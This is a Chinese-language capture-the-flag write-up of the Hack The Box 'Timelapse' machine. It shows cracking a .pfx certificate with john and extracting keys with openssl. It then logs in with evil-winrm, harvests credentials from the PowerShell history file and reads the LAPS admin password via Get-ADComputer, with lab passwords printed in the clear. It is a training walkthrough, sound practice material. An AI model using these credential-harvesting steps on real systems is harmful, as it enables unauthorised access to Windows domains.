---
title: "HTB · Timelapse"
published: 2024-10-11T14:38:00.000+00:00
description: "smb匿名访问： 疑似重置后的密码？ 7c3XlgsE 有密码： 破解： 但是这东西怎么用呢，后面刚好培训遇到了，pfx是一种存储个人信息的文件，简单理解可以理解为ssh密钥文件，不过普遍都是加密状态，需要解密，破解使用john即可： th"
category: "HTB"
tags: ["Windows"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 获取立足点

smb匿名访问：

![](./img-04.webp)

疑似重置后的密码？

7c3XlgsE

![](./img-05.webp)

有密码：

![](./img-06.webp)

破解：

![](./img-07.webp)

但是这东西怎么用呢，后面刚好培训遇到了，pfx是一种存储个人信息的文件，简单理解可以理解为ssh密钥文件，不过普遍都是加密状态，需要解密，破解使用john即可：

thuglegacy

![](./img-08.webp)

然后需要将从pfx格式的文件，

openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out key.pem -nodes

openssl pkcs12 -in legacyy_dev_auth.pfx -nokeys -out cert.pem

![](./img-09.webp)

evil-winrm -i 10.10.11.152 -c cert.pem -k key.pem -S

![](./img-10.webp)

## 提权

powershell历史文件位置：

$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

可以看到账号密码：

$p = ConvertTo-SecureString 'E3R$Q62^12p7PLlC%KWaxuaV' -AsPlainText -Force

$c = New-Object System.Management.Automation.PSCredential ('svc_deploy', $p)

![](./img-11.webp)

使用账号密码登录：

![](./img-12.webp)

查看当前权限：

又laps的读取权限：

![](./img-13.webp)

laps的解释：

![](./img-14.webp)

命令：

Get-ADComputer DC01 -property *

l@11Z8394&pq%$ksR(/87QMx

![](./img-15.webp)

![](./img-16.webp)

## 总结

这台靶机的难度其实不太好评判，因为主要涉及的问题在于认知问题，而不是思路上的缺陷。